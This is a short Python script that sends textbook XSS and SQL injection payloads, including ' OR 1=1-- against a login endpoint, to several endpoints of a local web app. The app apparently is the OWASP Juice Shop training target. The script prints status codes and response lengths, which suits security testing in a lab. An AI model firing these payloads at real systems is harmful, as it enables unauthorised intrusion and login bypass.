import requests

BASE = "http://localhost:3000"

ENDPOINTS = [
    {"method": "GET",  "path": "/rest/products/search", "param": "q"},
    {"method": "GET",  "path": "/api/Products",         "param": None},
    {"method": "POST", "path": "/rest/user/login",      "param": "email"},
    {"method": "GET",  "path": "/api/Challenges",       "param": None},
    {"method": "GET",  "path": "/api/Feedbacks",        "param": None},
]

PAYLOADS = [
    "test",
    "<script>alert(1)</script>",
    "' OR 1=1--",
    "1' ORDER BY 1--",
    "<img src=x onerror=alert(1)>",
]


def main():
    session = requests.Session()

    for ep in ENDPOINTS:
        method = ep["method"]
        url = BASE + ep["path"]
        param = ep["param"]

        test_payloads = PAYLOADS if param else [None]

        for payload in test_payloads:
            try:
                if method == "GET":
                    resp = session.get(url, params={param: payload} if param else None, timeout=10)
                else:
                    resp = session.post(url, json={param: payload} if param else None, timeout=10)

                print(f"{method} {ep['path']} payload={payload} status={resp.status_code} len={len(resp.text)}")
            except requests.RequestException as e:
                print(f"{method} {ep['path']} payload={payload} ERROR: {e}")


if __name__ == "__main__":
    main()
